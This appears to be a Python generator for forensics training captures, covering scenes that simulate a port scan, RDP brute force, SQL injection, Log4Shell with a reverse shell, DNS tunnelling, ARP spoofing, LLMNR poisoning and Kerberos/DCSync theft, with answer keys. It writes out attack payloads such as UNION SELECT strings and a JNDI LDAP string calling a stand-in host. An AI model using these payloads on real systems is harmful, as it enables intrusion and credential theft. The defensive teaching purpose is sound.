"""Scenes 34 to 43: one attack each. Who attacks has a documentation address (RFC 5737), and no program here can run."""

from faults import *
import base64, gzip

SEC = 'Security and forensics'


def move(t, f):  # wait until t
    f.t = max(f.t, t)
    return f


@scene(34, 'port-scan-from-inside', 'Someone is knocking on every door', SEC, E, '2026-12-03T21:14:00',
    'The alarm of the database server went off at night. Only the cleaning team was in the building, and one computer was on.',
    [('Who scans, and which server?', '192.168.10.88 tries 1,000 ports of 10.20.0.40 in about 25 seconds.', 'ip.src == 192.168.10.88 && tcp.flags.syn == 1 && tcp.flags.ack == 0'),
     ('Which ports are open?', '22, 80, 443 and 3306: the only ones that answer with SYN-ACK.', 'ip.src == 10.20.0.40 && tcp.flags.syn == 1 && tcp.flags.ack == 1'),
     ('What does it do next?', 'It returns to the open ports and reads the greeting of each service, to learn the versions.', 'ip.src == 10.20.0.40 && tcp.len > 0')],
    ['scan-port'])  # fmt: skip
def _():
    o = office('2026-12-03T21:14:00', 100, 6)
    a, s, up = '192.168.10.88', '10.20.0.40', (22, 80, 443, 3306)
    P = list(range(1, 940)) + [
        1433,
        1521,
        2049,
        2375,
        3000,
        3128,
        3306,
        3389,
        4444,
        5000,
        5060,
        5432,
        5601,
        5672,
        5900,
        5985,
        6379,
        6443,
        7001,
        8000,
        8008,
        8080,
        8081,
        8443,
        8888,
        9000,
        9090,
        9092,
        9100,
        9200,
        9300,
        9418,
        10000,
        11211,
        15672,
        27017,
        50000,
        50070,
        50075,
    ]
    P += [p for p in range(1000, 1100) if p not in P][: 1000 - len(P)]
    random.shuffle(P)
    assert len(P) == 1000
    sp = 41822
    for k, p in enumerate(P):
        f = Tcp(20 + k * 0.025 + random.uniform(0, 0.01), a, s, p, 0.0015, opt=[('MSS', 1460)])
        f.cp = sp
        f.raw(0, 'S', win=1024)
        f.q[0] += 1
        f.t += 0.0015
        if p in up:
            f.raw(1, 'SA')
            f.t += 0.0002
            f.raw(0, 'R', seq=f.q[0])
        else:
            f.q[1] = 0
            f.raw(1, 'RA', win=0)
    lines(52, a, s, 22, [(1, b'SSH-2.0-OpenSSH_8.2p1\r\n')])
    web(
        54,
        a,
        s,
        [
            (
                hreq('GET', '/', s, 'Mozilla/5.0 (compatible; ExampleScanner)'),
                hres(200, page('It works'), sv='Apache/2.4.41 (Ubuntu)'),
            )
        ],
    )
    lines(
        56,
        a,
        s,
        3306,
        [
            (
                1,
                b'\x4a\0\0\0\x0a8.0.31\0\x2a\0\0\0abcdefgh\0\xff\xf7\xff\2\0\xff\xdf\x15'
                + b'\0' * 10
                + b'ijklmnopqrst\0caching_sha2_password\0',
            )
        ],
    )
    tls(58, a, s, 'db01.example.local', 0.0015, k=1, ct=cert('db01.example.local', -300, 65))
    o.done(linux=[s])


def knock(t, c, s, user, stay=0):
    """remote desktop: the greeting shows the user name, and the rest goes encrypted"""
    f = Tcp(t, c, s, 3389, 0.03, cttl=112).open()
    k = b'Cookie: mstshash=' + user + b'\r\n\1\0\x08\0\3\0\0\0'
    say(
        f,
        b'\3\0' + struct.pack('>H', len(k) + 11) + bytes([len(k) + 6]) + b'\xe0\0\0\0\0\0' + k,
        b'\3\0\0\x13\x0e\xd0\0\0\x12\x34\0\2\x1f\x08\0\2\0\0\0',
    )
    f.req(hello('RDP')[:0] + hello('srv15.example.local'), shello() + cert('srv15.example.local', -40, 143), 0.002)
    f.req(pad(160), pad(260), 0.004)
    f.req(pad(620), pad(120), 0.01)
    if not stay:
        f.t += 0.02
        f.raw(1, 'RA')
        return f
    e = f.t + stay
    while f.t < e:
        f.req(pad(random.randint(60, 160)), random.randint(800, 9000), 0.02)
        f.t += random.uniform(0.1, 0.7)
    f.close()
    return f


@scene(35, 'remote-desktop-password-found', 'They guessed until it opened', SEC, M, '2026-12-05T03:22:00',
    'A server was left with remote desktop open to the Internet for a test, "only for one day". That was in October.',
    [('How many logins were refused before the good one?', '140, all from 203.0.113.145, one after the other.', 'tcp.dstport == 3389 && tcp.flags.syn == 1 && ip.src == 203.0.113.145'),
     ('How can you tell that it got in?', 'The last session does not fall after the login: it stays open for two minutes, with a lot of data going to the outside.', 'tcp.port == 3389 && tcp.len > 1000'),
     ('Which user names were tried?', 'administrator, admin, backup and suporte. They are readable in the first packet of each connection.', 'frame contains "mstshash"')],
    ['login-won'])  # fmt: skip
def _():
    o = office('2026-12-05T03:22:00', 420, 7)
    s = '10.20.0.15'
    for k in range(140):
        knock(
            12 + k * 1.72 + random.random() * 0.5,
            '203.0.113.145',
            s,
            (b'administrator', b'admin', b'backup', b'suporte')[k % 4],
        )
    knock(262, '203.0.113.145', s, b'backup', 122)
    o.done(more=[s])


@scene(36, 'sql-injection-leaks-users', 'The product page tells too much', SEC, M, '2026-12-08T22:41:00',
    'A customer says that their password of the shop is for sale on the Internet. The log of the web server was deleted by mistake.',
    [('Which page and parameter are attacked?', '/product, parameter id. A single quote there returns an error of MySQL.', 'http.response.code == 500'),
     ('Which request brought the users?', 'The one with UNION SELECT login,pass_hash FROM users. The answer is 200 and much larger than a product.', 'http.request.uri contains "pass_hash"'),
     ('How many accounts left?', '40, with e-mail and password hash. All are invented.', 'http contains "$2y$10$"')],
    ['web-attack'])  # fmt: skip
def _():
    o = office('2026-12-08T22:41:00', 120, 6)
    s, h, bad = '10.20.2.80', 'shop.example.com', '198.51.100.66'
    for k in range(26):
        c = '203.0.113.%d' % (10 + k % 9)
        web(
            2 + k * 4.4,
            c,
            s,
            [
                (hreq('GET', '/product?id=%d' % (20 + k), h), hres(200, page('Product %d' % (20 + k), n=1800))),
                (hreq('GET', '/style.css', h), hres(200, b'body{margin:0}' * 60, 'text/css')),
            ],
            0.04,
        )
    ua = 'ExampleSQLTool/1.8'
    err = b"You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''' at line 1"
    P = [
        ("/product?id=21'", 500, err),
        ('/product?id=21%20AND%201=1', 200, page('Product 21', n=1800)),
        ('/product?id=21%20AND%201=2', 200, page('Product not found')),
    ]
    P += [
        (
            '/product?id=21%%20ORDER%%20BY%%20%d' % n,
            200 if n < 6 else 500,
            page('Product 21', n=1800) if n < 6 else b"Unknown column '6' in 'order clause'",
        )
        for n in range(1, 7)
    ]
    P += [('/product?id=-1%20UNION%20SELECT%201,2,database(),version(),5--%20', 200, page('shop', '<p>8.0.36</p>')),
          ('/product?id=-1%20UNION%20SELECT%201,2,table_name,4,5%20FROM%20information_schema.tables%20WHERE%20table_schema=database()--%20', 200, page('orders', '<p>products</p><p>sessions</p><p>users</p>'))]  # fmt: skip
    A64 = './ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'
    rows = ''.join(
        '<tr><td>customer%02d@example.org</td><td>$2y$10$%s</td></tr>'
        % (i, ''.join(random.choice(A64) for _ in range(53)))
        for i in range(40)
    )
    P += [
        (
            '/product?id=-1%20UNION%20SELECT%201,login,pass_hash,4,5%20FROM%20users--%20',
            200,
            page('Users', '<table>' + rows + '</table>'),
        )
    ]
    t = 41
    for u, st, b in P:
        web(t, bad, s, [(hreq('GET', u, h, ua), hres(st, b))], 0.09)
        t += random.uniform(1.2, 5)
    o.done(linux=[s])


@scene(37, 'log4shell-to-remote-shell', 'A strange line in the User-Agent', SEC, H, '2026-12-11T04:37:00',
    'At dawn a Java application server began to speak to an address that nobody knows. The application kept working.',
    [('How did the attack come in?', 'In the header User-Agent of a login request: ${jndi:ldap://198.51.100.77:1389/a}.', 'http.user_agent contains "jndi"'),
     ('What did the server do with it?', 'It obeyed: opened LDAP to 198.51.100.77:1389 and then downloaded /Exploit.class from port 8000.', 'http.request.uri == "/Exploit.class"'),
     ('Did the attacker get control?', 'Yes. The server opens a connection to port 4444 and answers the command id with uid=998(tomcat).', 'tcp.port == 4444 && tcp.len > 0'),
     ('What was read?', 'The list of users (/etc/passwd) and the configuration of the database in application.yml.', 'frame contains "application.yml"')],
    ['web-hit', 'rev-shell'], ng='ens192')  # fmt: skip
def _():
    o = office('2026-12-11T04:37:00', 150, 7)
    s, h, x = '10.20.2.90', 'portal.example.com', '198.51.100.77'
    for k in range(20):
        web(
            2 + k * 7.1,
            '203.0.113.%d' % (20 + k % 6),
            s,
            [(hreq('GET', '/login', h), hres(200, page('Sign in', n=900), sv='Apache-Coyote/1.1'))],
            0.05,
            8080,
        )
    web(
        48,
        x,
        s,
        [
            (
                hreq('GET', '/login', h, '${jndi:ldap://198.51.100.77:1389/a}'),
                hres(200, page('Sign in', n=900), sv='Apache-Coyote/1.1'),
                0.4,
            )
        ],
        0.11,
        8080,
    )
    at = lambda n, v: ber(0x30, ber(4, n), ber(0x31, ber(4, v)))
    ent = ber(
        0x30,
        ber(2, b'\2'),
        ber(
            0x64,
            ber(4, b'a'),
            ber(
                0x30,
                at(b'javaClassName', b'foo'),
                at(b'javaCodeBase', b'http://198.51.100.77:8000/'),
                at(b'objectClass', b'javaNamingReference'),
                at(b'javaFactory', b'Exploit'),
            ),
        ),
    )
    lines(48.3, s, x, 1389, [(0, bytes.fromhex('300c020101600702010304008000')), (1, bytes.fromhex('300c02010161070a010004000400')),
        (0, ber(0x30, ber(2, b'\2'), ber(0x63, ber(4, b'a'), ber(10, b'\0'), ber(10, b'\3'), ber(2, b'\0'), ber(2, b'\0'), ber(1, b'\0'), ber(0x87, b'objectClass'), ber(0x30)))),
        (1, ent + bytes.fromhex('300c02010265070a010004000400'))], 0.11)  # fmt: skip
    web(
        49.6,
        s,
        x,
        [
            (
                hreq('GET', '/Exploit.class', x + ':8000', 'Java/11.0.2'),
                hres(
                    200,
                    b'\xca\xfe\xba\xbe\0\0\0\x37TRAINING SAMPLE, NOT A REAL CLASS. ' * 9,
                    'application/java-vm',
                    sv='SimpleHTTP/0.6 Python/3.11',
                ),
            )
        ],
        0.11,
        8000,
    )
    p = b'tomcat@portal01:/opt/app$ '
    cmd = [(b'id\n', b'uid=998(tomcat) gid=998(tomcat) groups=998(tomcat)\n'), (b'hostname\n', b'portal01\n'),
           (b'cat /etc/passwd\n', b'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\ntomcat:x:998:998:Apache Tomcat:/opt/app:/bin/bash\n'),
           (b'cat config/application.yml\n', b'spring:\n  datasource:\n    url: jdbc:postgresql://10.20.0.31:5432/portal\n    username: portal\n    password: Example-Only-3\n'),
           (b'ls /home\n', b'backup\ndeploy\n')]  # fmt: skip
    m = [(0, p)]
    for a, b in cmd:
        m += [(1, a), (0, b + p)]
    lines(51, s, x, 4444, m, 0.11, False, 5)
    o.done(linux=[s])


SECRET = 'id;name;card;limit\n' + ''.join(
    '%d;Customer %03d;4000 00xx xxxx %04d;%d\n' % (4400 + i, i, i * 37 % 10000, 500 + i * 130 % 9000)
    for i in range(400)
)


@scene(38, 'dns-tunnel', 'Files that leave as names', SEC, H, '2026-12-13T01:09:00',
    'The firewall blocks everything on that server except DNS. Even so, a list of customers appeared outside.',
    [('Which domain carries the data?', 't.update-sync.example. One server asks for hundreds of names under it, none of them twice.', 'dns.qry.name contains "update-sync.example" && dns.flags.response == 0'),
     ('What does the first part of each name hold?', 'A piece of the file, in base32. The second part is its number in the sequence.', 'dns.qry.name contains "000.t.update-sync"'),
     ('What left?', 'A list of 400 customers. Join the first parts in order, turn them to upper case and decode the base32: it is a CSV file inside a gzip.', None)],
    ['dns-tun'], tip='tshark -r FILE -Y "dns.flags.response == 0 && dns.qry.name contains update-sync" -T fields -e dns.qry.name')  # fmt: skip
def _():
    o = office('2026-12-13T01:09:00', 200, 6)
    c = '192.168.10.40'
    b = gzip.compress(SECRET.encode(), 9, mtime=0)
    for k, i in enumerate(range(0, len(b), 35)):
        n = '%s.%03x.t.update-sync.example' % (base64.b32encode(b[i : i + 35]).decode().strip('=').lower(), k)
        B['q'](
            20 + k * 0.9 + random.uniform(0, 0.3),
            n,
            'TXT',
            c,
            o.dns,
            rt=0.05,
            an=DNSRR(rrname=n, type='TXT', rdata=['ok%03x' % k], ttl=1),
        )
    o.done(linux=[c])


@scene(39, 'beacon-with-jitter', 'Every minute, more or less', SEC, H, '2026-12-14T19:00:00',
    'The antivirus says that the computer is clean. A colleague insists that it "calls home". You have 50 minutes of traffic.',
    [('Which destination is visited at a pace?', '203.0.113.99 (sync.metrics-cdn.example), by 192.168.10.24, about once a minute.', 'ip.addr == 203.0.113.99 && tcp.flags.syn == 1'),
     ('Is the interval exact?', 'No. It varies up to 20% on purpose, to look like a person. The size, on the contrary, is always almost the same.', 'ip.src == 203.0.113.99 && tcp.len > 0'),
     ('What else sets it apart?', 'No other computer visits that address, and the visits do not follow the work of the person.', 'dns.qry.name == "sync.metrics-cdn.example"')],
    ['beacon'])  # fmt: skip
def _():
    o = office('2026-12-14T19:00:00', 3000, 16, ad=False)
    c, n, a = '192.168.10.24', 'sync.metrics-cdn.example', '203.0.113.99'
    ct = cert(n, -4, 86)
    t = 22
    while t < 2985:
        if t < 60 or random.random() < 0.3:
            dns(t - 0.05, c, o.dns, n, a, rt=0.03)
        tls(t, c, a, n, 0.041, 0.01, 1, (180, 200), (410, 430), ct=ct)
        t += 60 * random.uniform(0.8, 1.2)
    o.done()


@scene(40, 'arp-spoofing', 'A stranger in the middle', SEC, M, '2026-12-16T17:25:00',
    'On the network of the reception, one person lost their account twice this week. Their computer has nothing wrong.',
    [('Which address does the attacker take over?', '192.168.10.1, the gateway. The MAC 02:0c:29:66:66:66 says that it is the owner, every two seconds.', 'arp.src.proto_ipv4 == 192.168.10.1 && eth.src == 02:0c:29:66:66:66'),
     ('Who is the victim?', '192.168.10.31. From 20 seconds on, its packets go to the attacker, who passes them on with one less TTL.', 'ip.src == 192.168.10.31 && eth.dst == 02:0c:29:66:66:66'),
     ('What did the attacker read?', 'The login of a page without HTTPS: user marina.', 'http.request.method == "POST"')],
    ['arp-dup'])  # fmt: skip
def _():
    o = office('2026-12-16T17:25:00', 100, 2)
    v, m = '192.168.10.31', '02:0c:29:66:66:66'
    [o.web(4 + k * 7, v) for k in range(13)]
    [arpq(3 + k * 15, v, o.gw, am=None, m=o.gm) for k in range(2)]
    b = b'user=marina&password=Example-Only-4'
    web(
        58,
        v,
        '198.51.100.88',
        [
            (hreq('GET', '/login', 'club.example.org'), hres(200, page('Members', n=700))),
            (
                hreq(
                    'POST',
                    '/login',
                    'club.example.org',
                    hd='Content-Type: application/x-www-form-urlencoded\r\n',
                    body=b,
                ),
                hres(302, rh='Location: /home\r\nSet-Cookie: sid=9c1f0a77; HttpOnly\r\n'),
            ),
        ],
        0.03,
        stay=2,
    )
    o.done()
    hx = lambda x: bytes.fromhex(x.replace(':', ''))
    M, G = hx(m), hx('00:1b:54:aa:00:01')
    ME = next(b[6:12] for t, b, l in gen.OUT if b[12:14] == b'\x08\0' and b[26:30] == bytes([192, 168, 10, 31]))
    out = []
    for t, b, l in gen.OUT:
        if (
            t > 20
            and b[12:14] == b'\x08\0'
            and bytes([192, 168, 10, 31]) in (b[26:30], b[30:34])
            and G in (b[:6], b[6:12])
        ):
            up = b[6:12] == ME
            p = Ether(b)
            p[IP].ttl -= 1
            del p[IP].chksum
            again = bytes(p)
            out += [
                (t, (M + b[6:12] if up else M + G) + b[12:], l),
                (t + 0.00025, (G + M if up else ME + M) + again[12:], l),
            ]
        else:
            out.append((t, b, l))
    gen.OUT[:] = out
    vm, gip = ':'.join('%02x' % x for x in ME), '192.168.10.1'
    for k in range(39):
        put(20 + k * 2, Ether(src=m, dst=vm) / ARP(op=2, hwsrc=m, psrc=gip, hwdst=vm, pdst=v))
        put(
            20.01 + k * 2,
            Ether(src=m, dst='00:1b:54:aa:00:01') / ARP(op=2, hwsrc=m, psrc=v, hwdst='00:1b:54:aa:00:01', pdst=gip),
        )


@scene(41, 'llmnr-poisoning', 'The computer that answers to any name', SEC, M, '2026-12-17T08:33:00',
    'One typing mistake in the name of a server is enough for a password hash to fall into the wrong hands. Find out how.',
    [('Who answers for names that do not exist?', '192.168.10.66. It says "that is me" to every question, whatever the name.', 'llmnr && ip.src == 192.168.10.66'),
     ('What happens after the answer?', 'The computers open SMB to it and sign in by themselves, with NTLM.', 'ntlmssp.messagetype == 3'),
     ('Which users gave their hash away?', 'maria.lopes, joao.reis and carla.dias.', 'ntlmssp.auth.username'),
     ('How is it avoided?', 'Turn LLMNR and NetBIOS off by group policy, and require SMB signing.', None)],
    ['name-conflict-local'])  # fmt: skip
def _():
    o = office('2026-12-17T08:33:00', 110)
    bad = '192.168.10.66'
    N = [
        ('fileserv', 22, 'maria.lopes'),
        ('intranett', 24, 'joao.reis'),
        ('prinsrv', 31, ''),
        ('sharepiont', 33, 'carla.dias'),
        ('wpad', 35, ''),
        ('bkp-old', 22, 'maria.lopes'),
        ('erpp', 24, 'joao.reis'),
    ]
    for k, (n, c, u) in enumerate(N):
        t, c, i, p = 6 + k * 13.7, '192.168.10.%d' % c, 80 + k * 131, 50200 + k
        dns(t - 0.4, c, o.dns, n + '.example.local', rc=3)
        B['asks'](t, n, i, p, c)
        B['said'](t + 0.0021, bad, n, bad, i, p, c)
        if u:
            f = Tcp(t + 0.01, c, bad, 445, 0.0009).open()
            ty1 = b'NTLMSSP\0\1\0\0\0' + struct.pack('<I', 0xE2088297) + b'\0' * 16 + b'\x0a\0\x63\x45\0\0\0\x0f'
            B['conv'](0, 445, B['nego'](1) + [(0, B['sm'](1, 0, b'\x19\0\0\1' + b'\0' * 8 + struct.pack('<HH', 88, len(ty1)) + b'\0' * 8 + ty1, mid=2, sess=0)),
                (1, B['sm'](1, 1, struct.pack('<HHHH', 9, 0, 72, len(B['ch'](b'8bytes!!'))) + B['ch'](random.randbytes(8)), 0xC0000016, mid=2)),
                (0, B['sm'](1, 0, b'\x19\0\0\1' + b'\0' * 8 + struct.pack('<HH', 88, len(B['nt'](u))) + b'\0' * 8 + B['nt'](u), mid=3)),
                (1, B['sm'](1, 1, b'\x09\0\0\0\0\0\0\0', 0xC000006D, mid=3))], f=f)  # fmt: skip
    o.done(linux=[bad])


def rpc(t, i, ops, c, s, port=49667):
    """calls to a service of Windows, with the content sealed: only the service and the number of each operation can be read"""
    L2, L4 = (lambda n: struct.pack('<H', n)), (lambda n: struct.pack('<I', n))
    ndr = B['g2b']('8a885d04-1ceb-11c9-9fe8-08002b104860') + L4(2)

    def seal(ty, head, n, cid):
        n += -n % 16
        b = head + random.randbytes(n) + b'\x09\6\0\0' + L4(79231) + b'\1\0\0\0' + random.randbytes(12)
        return bytes([5, 0, ty, 3, 16, 0, 0, 0]) + L2(16 + len(b)) + L2(16) + L4(cid) + b

    m = [(0, B['pdu'](11, L2(4280) * 2 + L4(0) + b'\1\0\0\0' + L2(0) + b'\1\0' + B['g2b'](B['UUID'][i]) + L4({'drsuapi': 4, 'svcctl': 2, 'wmi': 0}.get(i, 1)) + ndr, 1)),
         (1, B['pdu'](12, L2(4280) * 2 + L4(1) + L2(4) + b'135\0' + b'\0\0' + b'\1\0\0\0' + b'\0\0\0\0' + ndr, 1))]  # fmt: skip
    for k, (o, up, down) in enumerate(ops):
        m += [(0, seal(0, L4(up) + L2(0) + L2(o), up, 2 + k)), (1, seal(2, L4(down) + L2(0) + b'\0\0', down, 2 + k))]
    return B['conv'](t, port, m, c, s)


@scene(42, 'domain-credentials-theft', 'From one computer to the whole domain', SEC, H, '2026-12-18T23:48:00',
    'The night shift noticed that a controller of the domain was busy. All that is known is that it started at a computer of the accounting department.',
    [('What does 192.168.10.57 ask for first?', 'Kerberos tickets for nine SQL service accounts in four seconds, all with the old RC4 cipher, which is easy to break offline.', 'kerberos.msg_type == 12 && ip.src == 192.168.10.57'),
     ('What does it do six minutes later?', 'It asks the controller to replicate the directory (DRSUAPI, DsGetNCChanges), as if it were another controller.', 'drsuapi'),
     ('What is the consequence?', 'The hashes of every account left, krbtgt included. The whole domain has to be treated as lost.', None)],
    ['krb-roast', 'ad-dcsync'])  # fmt: skip
def _():
    o = office('2026-12-18T23:48:00', 500, 8)
    v = '192.168.10.57'
    A['S'] = o.dc
    for k in range(14):
        A['C'] = o.c[k % 7]
        kdc(5 + k * 31, 'user%02d' % (k % 7))
        kdc(5.02 + k * 31, 'user%02d' % (k % 7), 'cifs/files01.example.local')
    A['C'] = v
    kdc(60, 'paula.nunes')
    for k in range(9):
        kdc(62 + k * 0.45, 'paula.nunes', 'MSSQLSvc/db%02d.example.local:1433' % (k + 1), 23)
    rpc(
        425,
        'drsuapi',
        [(0, 60, 60), (12, 90, 160)] + [(3, 260, random.randint(1500, 4000)) for _ in range(30)] + [(1, 20, 20)],
        v,
        o.dc,
    )
    o.done()


@scene(43, 'passwords-in-the-clear', 'What anyone on the network can read', SEC, E, '2026-12-19T10:10:00',
    'An auditor plugged into the network for two minutes and wrote six passwords on a piece of paper. Find all of them.',
    [('Which protocols give passwords away?', 'FTP, Telnet, HTTP (two of them: Basic and a form), POP3 and IMAP.', 'ftp.request.command == "PASS"'),
     ('Which accounts are exposed?', 'webmaster (FTP), admin (Telnet), camera (HTTP Basic), rafael (form), bruno@example.com (POP3) and lia@example.com (IMAP).', 'http.authorization'),
     ('What came with the FTP login?', 'A file, price-list.csv, also readable from the first to the last line.', 'ftp-data')],
    ['clear-auth', 'clear-form', 'clear-mail', 'clear-proto'])  # fmt: skip
def _():
    o = office('2026-12-19T10:10:00', 120)
    csv = 'sku;price\n' + ''.join('A-%d;%.2f\n' % (100 + i, 10 + i * 3.7) for i in range(120))
    F = '10.20.2.21'
    lines(8, o.c[1], F, 21, [(1, b'220 FTP server ready.\r\n'), (0, b'USER webmaster\r\n'), (1, b'331 Password required.\r\n'), (0, b'PASS Example-Only-5\r\n'), (1, b'230 Logged in.\r\n'),
        (0, b'TYPE I\r\n'), (1, b'200 Type set to I.\r\n'), (0, b'PASV\r\n'), (1, b'227 Entering Passive Mode (10,20,2,21,195,80)\r\n'), (0, b'STOR price-list.csv\r\n'), (1, b'150 Ok to send data.\r\n'), (1, b'226 Transfer complete.\r\n'), (0, b'QUIT\r\n'), (1, b'221 Goodbye.\r\n')], gap=0.2)  # fmt: skip
    st = [t for t, b, l in gen.OUT if b'STOR price-list' in b][0]
    lines(st - 0.02, o.c[1], F, 50000, [(0, csv.encode())], gap=0.001)
    tel = (
        [(1, b'\xff\xfd\x18\xff\xfd\x1f'), (0, b'\xff\xfc\x18\xff\xfc\x1f'), (1, b'\r\nswitch-floor2 login: ')]
        + [m for ch in 'admin' for m in ((0, ch.encode()), (1, ch.encode()))]
        + [(0, b'\r\n'), (1, b'\r\nPassword: ')]
        + [(0, ch.encode()) for ch in 'Example-Only-6']
        + [
            (0, b'\r\n'),
            (1, b'\r\nswitch-floor2# '),
            (0, b'show version\r\n'),
            (1, b'show version\r\nExample Switch OS 9.2, uptime 214 days\r\nswitch-floor2# '),
        ]
    )
    lines(22, o.c[3], '10.20.255.12', 23, tel, gap=0.12)
    au = 'Authorization: Basic %s\r\n' % base64.b64encode(b'camera:Example-Only-7').decode()
    web(
        41,
        o.c[4],
        '10.20.2.33',
        [
            (hreq('GET', '/snapshot.cgi', '10.20.2.33'), hres(401, rh='WWW-Authenticate: Basic realm="Camera 3"\r\n')),
            (
                hreq('GET', '/snapshot.cgi', '10.20.2.33', hd=au),
                hres(
                    200,
                    b'BM'
                    + struct.pack('<IIIIiiHHIIiiII', 54 + 9216, 0, 54, 40, 64, 48, 1, 24, 0, 9216, 2835, 2835, 0, 0)
                    + bytes((x * 3 + y * 2 + i * 20) % 256 for y in range(48) for x in range(64) for i in range(3)),
                    'image/bmp',
                ),
            ),
        ],
    )
    web(
        60,
        o.c[5],
        '10.20.2.44',
        [
            (
                hreq(
                    'POST',
                    '/login.php',
                    'timesheet.example.local',
                    hd='Content-Type: application/x-www-form-urlencoded\r\n',
                    body=b'user=rafael&password=Example-Only-8',
                ),
                hres(302, rh='Location: /home\r\n'),
            )
        ],
    )
    lines(
        77,
        o.c[6],
        '198.51.100.25',
        110,
        [
            (1, b'+OK POP3 ready\r\n'),
            (0, b'USER bruno@example.com\r\n'),
            (1, b'+OK\r\n'),
            (0, b'PASS Example-Only-9\r\n'),
            (1, b'+OK Logged in.\r\n'),
            (0, b'STAT\r\n'),
            (1, b'+OK 0 0\r\n'),
            (0, b'QUIT\r\n'),
            (1, b'+OK Bye\r\n'),
        ],
        0.012,
        gap=0.1,
    )
    lines(
        92,
        o.c[2],
        '198.51.100.25',
        143,
        [
            (1, b'* OK IMAP4rev1 ready\r\n'),
            (0, b'a1 LOGIN lia@example.com Example-Only-10\r\n'),
            (1, b'a1 OK Logged in\r\n'),
            (0, b'a2 SELECT INBOX\r\n'),
            (1, b'* 0 EXISTS\r\n* 0 RECENT\r\na2 OK [READ-WRITE] Done\r\n'),
            (0, b'a3 LOGOUT\r\n'),
            (1, b'* BYE\r\na3 OK Logged out\r\n'),
        ],
        0.012,
        gap=0.1,
    )
    o.done(linux=[F])
